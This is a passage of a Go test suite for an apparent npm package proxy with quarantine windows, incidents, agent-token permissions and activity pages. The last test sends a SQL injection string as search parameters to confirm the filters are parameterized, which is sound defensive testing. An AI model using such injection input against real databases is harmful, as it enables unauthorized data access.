	w.addNPM("demo", "1.0.0", map[string]string{"1.0.0": oldTime})
	req, _ := http.NewRequest("HEAD", w.front.URL+"/npm/demo/-/demo-1.0.0.tgz", nil)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != 200 || w.events("cleared") != 0 {
		t.Fatalf("%d, %d downloads", resp.StatusCode, w.events("cleared"))
	}
	if code, _ := w.get("/npm/demo/-/demo-1.0.0.tgz"); code != 200 || w.events("cleared") != 1 {
		t.Fatalf("GET: %d, %d downloads", code, w.events("cleared"))
	}
}

func TestResolvedIncidentReopensOnlyForSomethingNew(t *testing.T) {
	w := newWorld(t)
	ctx := t.Context()
	open := func() (int, bool) {
		var n int
		var resolved int64
		w.s.db.QueryRow(`SELECT count(*), coalesce(max(resolved_at),0) FROM incidents WHERE name='demo'`).Scan(&n, &resolved)
		return n, resolved == 0
	}
	if !w.s.openIncident(ctx, "hash-changed", "npm", "demo", "1.0.0", "first") {
		t.Fatal("not opened")
	}
	if w.s.openIncident(ctx, "hash-changed", "npm", "demo", "1.0.0", "second, while open") {
		t.Fatal("an open incident alerted again")
	}
	if _, err := w.s.db.Exec(`UPDATE incidents SET resolved_at=1 WHERE name='demo'`); err != nil {
		t.Fatal(err)
	}
	if w.s.openIncident(ctx, "hash-changed", "npm", "demo", "1.0.0", "first") {
		t.Fatal("the same thing reopened a resolved incident")
	}
	if !w.s.openIncident(ctx, "hash-changed", "npm", "demo", "1.0.0", "something new") {
		t.Fatal("something new didn't reopen it")
	}
	if n, isOpen := open(); n != 1 || !isOpen {
		t.Fatalf("%d incidents, open %v", n, isOpen)
	}
}

func TestAgentWithoutWhoPulledDoesntSeeApprovers(t *testing.T) {
	w := newWorld(t)
	w.s.cfg.Allowed = []string{"@example.com"}
	w.s.cfg.Admins = []string{"alice@example.com"}
	w.addNPM("demo", "2.0.0", map[string]string{"1.0.0": oldTime, "2.0.0": newTime})
	if code, body, _ := w.form(w.sessionFor("alice@example.com"), "/overrides", url.Values{"eco": {"npm"}, "name": {"demo"}, "version": {"2.0.0"}, "action": {"allow"}, "reason": {"reviewed"}, "expires_days": {"0"}}); code != 303 {
		t.Fatalf("%d %s", code, body)
	}
	if text := callOK(t, w.agent(w.agentToken(nil)), "get_release", rel("demo", "2.0.0")); strings.Contains(text, "alice") || !strings.Contains(text, "a person") {
		t.Fatalf("no permission: %s", text)
	}
	if text := callOK(t, w.agent(w.agentToken(url.Values{"who_pulled": {"on"}})), "get_release", rel("demo", "2.0.0")); !strings.Contains(text, "alice@example.com") {
		t.Fatalf("with permission: %s", text)
	}
}

func TestPendingRequestsAreCapped(t *testing.T) {
	w := newWorld(t)
	w.s.cfg.Allowed = []string{"@example.com"}
	viewer := w.sessionFor("dev@example.com")
	send := func(i int) int {
		code, _, _ := w.form(viewer, "/requests", url.Values{"eco": {"npm"}, "name": {"demo"}, "version": {fmt.Sprintf("1.0.%d", i)}, "reason": {"needed"}})
		return code
	}
	for i := range maxPendingRequests {
		if got := send(i); got != 303 {
			t.Fatalf("request %d: %d", i, got)
		}
	}
	if got := send(maxPendingRequests); got != 429 {
		t.Fatalf("over the cap: %d", got)
	}
}

func TestRepeatedAssessmentsAlertOnce(t *testing.T) {
	w := newWorld(t)
	got := w.webhookCapture()
	w.addNPM("demo", "2.0.0", map[string]string{"1.0.0": oldTime, "2.0.0": newTime})
	s := w.agent(w.agentToken(nil))
	args := with(rel("demo", "2.0.0"), "verdict", "suspicious", "confidence", "low", "reasoning", "odd")
	for range 3 {
		callOK(t, s, "submit_assessment", args)
	}
	<-got
	select {
	case m := <-got:
		t.Fatalf("second alert: %s", m)
	case <-time.After(300 * time.Millisecond):
	}
}

func TestQuarantineIsSetFromThePackage(t *testing.T) {
	w := newWorld(t)
	admin := w.adminBrowser()
	following := *admin
	following.CheckRedirect = nil
	open := func(c *http.Client, path string) (string, string) {
		resp, err := c.Get(w.front.URL + path)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		body, _ := io.ReadAll(resp.Body)
		return resp.Request.URL.Path, string(body)
	}
	w.addNPM("fresh", "1.0.0", map[string]string{"1.0.0": newTime})

	// Searching for a package nobody has requested opens it, looked up upstream.
	at, body := open(&following, "/packages?q=fresh&eco=npm")
	if at != "/packages/npm/fresh" || !strings.Contains(body, `action="/settings/quarantine"`) {
		t.Fatalf("at %s:\n%s", at, body)
	}
	if !strings.Contains(body, `value="7"`) {
		t.Fatal("the form should show the current window")
	}
	if _, page := open(&following, "/packages?q=not-on-any-registry&eco=npm"); !strings.Contains(page, "not found") {
		t.Fatalf("unknown package:\n%s", page)
	}
	// A reserved name is answered locally, and isn't looked up.
	before := w.upstream.Load()
	if _, page := open(&following, "/packages?q=acme-secret&eco=npm"); !strings.Contains(page, "is reserved") || w.upstream.Load() != before {
		t.Fatalf("reserved, upstream %d to %d:\n%s", before, w.upstream.Load(), page)
	}

	// A rule for a package that has never been downloaded takes effect and is easy to find again.
	if code, _ := w.get("/npm/fresh/-/fresh-1.0.0.tgz"); code != 403 {
		t.Fatalf("held: %d", code)
	}
	code, _, res := w.form(admin, "/settings/quarantine", url.Values{"eco": {"npm"}, "name": {"fresh"}, "value": {"1"}, "unit": {"hours"}, "back": {"package"}})
	if code != 303 || !strings.HasPrefix(res.Header.Get("Location"), "/packages/npm/fresh") {
		t.Fatalf("%d to %s", code, res.Header.Get("Location"))
	}
	if code, _ := w.get("/npm/fresh/-/fresh-1.0.0.tgz"); code != 200 {
		t.Fatalf("after the rule: %d", code)
	}
	if _, page := w.page(admin, "/packages"); !strings.Contains(page, "their own quarantine") || !strings.Contains(page, `href="/packages/npm/fresh"`) {
		t.Fatalf("list:\n%s", page)
	}
	if _, page := w.page(admin, "/settings"); strings.Contains(page, "Quarantine by package") || !strings.Contains(page, "Quarantine by registry") {
		t.Fatalf("settings:\n%s", page)
	}
	code, _, res = w.form(admin, "/settings/quarantine/delete", url.Values{"eco": {"npm"}, "name": {"fresh"}, "back": {"packages"}})
	if code != 303 || !strings.HasPrefix(res.Header.Get("Location"), "/packages") || strings.Contains(res.Header.Get("Location"), "fresh") {
		t.Fatalf("%d to %s", code, res.Header.Get("Location"))
	}
	if _, page := w.page(admin, "/packages"); strings.Contains(page, "their own quarantine") {
		t.Fatal("the rule should be gone")
	}

	// Viewers can see rules, but not change them.
	w.s.cfg.Allowed = []string{"@example.com"}
	w.form(admin, "/settings/quarantine", url.Values{"eco": {"npm"}, "name": {"fresh"}, "value": {"1"}, "unit": {"days"}})
	viewer := w.sessionFor("dev@example.com")
	if _, page := w.page(viewer, "/packages"); !strings.Contains(page, "their own quarantine") || strings.Contains(page, "/settings/quarantine/delete") {
		t.Fatalf("viewer's list:\n%s", page)
	}
	if _, page := w.page(viewer, "/packages/npm/fresh"); strings.Contains(page, `action="/settings/quarantine"`) {
		t.Fatal("viewers can't have the form")
	}

	// A rule in the config file is shown as such, without a form that would refuse the change.
	w.s.cfg.Managed = &managedSettings{File: "p.yaml", Quarantine: map[string]time.Duration{"npm\x00coded": time.Hour}}
	w.addNPM("coded", "1.0.0", map[string]string{"1.0.0": oldTime})
	if _, page := w.page(admin, "/packages/npm/coded"); !strings.Contains(page, "In code") || strings.Contains(page, `action="/settings/quarantine"`) {
		t.Fatalf("managed:\n%s", page)
	}
}

func TestActivityIncludesDownloads(t *testing.T) {
	w := newWorld(t)
	admin := w.adminBrowser()
	w.addNPM("alpha", "1.0.0", map[string]string{"1.0.0": oldTime})
	w.addNPM("beta", "1.0.0", map[string]string{"1.0.0": newTime})
	for range activityPageSize + 5 {
		w.get("/npm/alpha/-/alpha-1.0.0.tgz")
	}
	w.get("/npm/beta/-/beta-1.0.0.tgz")

	if _, page := w.page(admin, "/activity"); strings.Contains(page, `href="/downloads"`) || !strings.Contains(page, "Refused") && !strings.Contains(page, "Held") {
		t.Fatalf("all activity:\n%s", page)
	}
	code, page := w.page(admin, "/activity?status=cleared&package=alph")
	want := fmt.Sprintf("%d downloads", activityPageSize+5)
	if code != 200 || !strings.Contains(page, want) || !strings.Contains(page, "Last download") {
		t.Fatalf("downloads tab:\n%s", page)
	}
	// Links keep the search, with their separators intact, and paging reaches the rest.
	if !strings.Contains(page, `href="/activity.csv?package=alph&amp;status=cleared"`) || !strings.Contains(page, `href="/activity?package=alph"`) {
		t.Fatalf("links:\n%s", page)
	}
	j := strings.Index(page, "Show older activity")
	if j < 0 {
		t.Fatal("no pager")
	}
	start := strings.LastIndex(page[:j], `href="`) + len(`href="`)
	next := strings.ReplaceAll(page[start:strings.Index(page[start:], `"`)+start], "&amp;", "&")
	if !strings.Contains(next, "before=") || !strings.Contains(next, "package=alph") || !strings.Contains(next, "status=cleared") {
		t.Fatalf("pager: %s", next)
	}
	if code, older := w.page(admin, next); code != 200 || !strings.Contains(older, "alpha") || strings.Contains(older, "Show older activity") {
		t.Fatalf("older: %d", code)
	}
	// Other tabs have a search too, and the export follows the tab.
	if _, page := w.page(admin, "/activity?status=held&package=beta"); !strings.Contains(page, "beta") || strings.Contains(page, "Last download") {
		t.Fatalf("held tab:\n%s", page)
	}
	resp, err := admin.Get(w.front.URL + "/activity.csv?status=held")
	if err != nil {
		t.Fatal(err)
	}
	csvBody, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if !strings.Contains(string(csvBody), "beta") || strings.Contains(string(csvBody), "alpha") {
		t.Fatalf("csv:\n%s", csvBody)
	}
	// Old links keep working.
	following := *admin
	following.CheckRedirect = nil
	resp, err = following.Get(w.front.URL + "/downloads?package=alph")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if q := resp.Request.URL; q.Path != "/activity" || q.Query().Get("status") != "cleared" || q.Query().Get("package") != "alph" {
		t.Fatalf("redirected to %s", q)
	}
	// Every filter is a parameter, and an unknown tab is just all activity.
	if code, _ := w.page(admin, "/activity?status="+url.QueryEscape("' OR 1=1 --")+"&package="+url.QueryEscape("' OR 1=1 --")); code != 200 {
		t.Fatalf("hostile search: %d", code)
	}
}
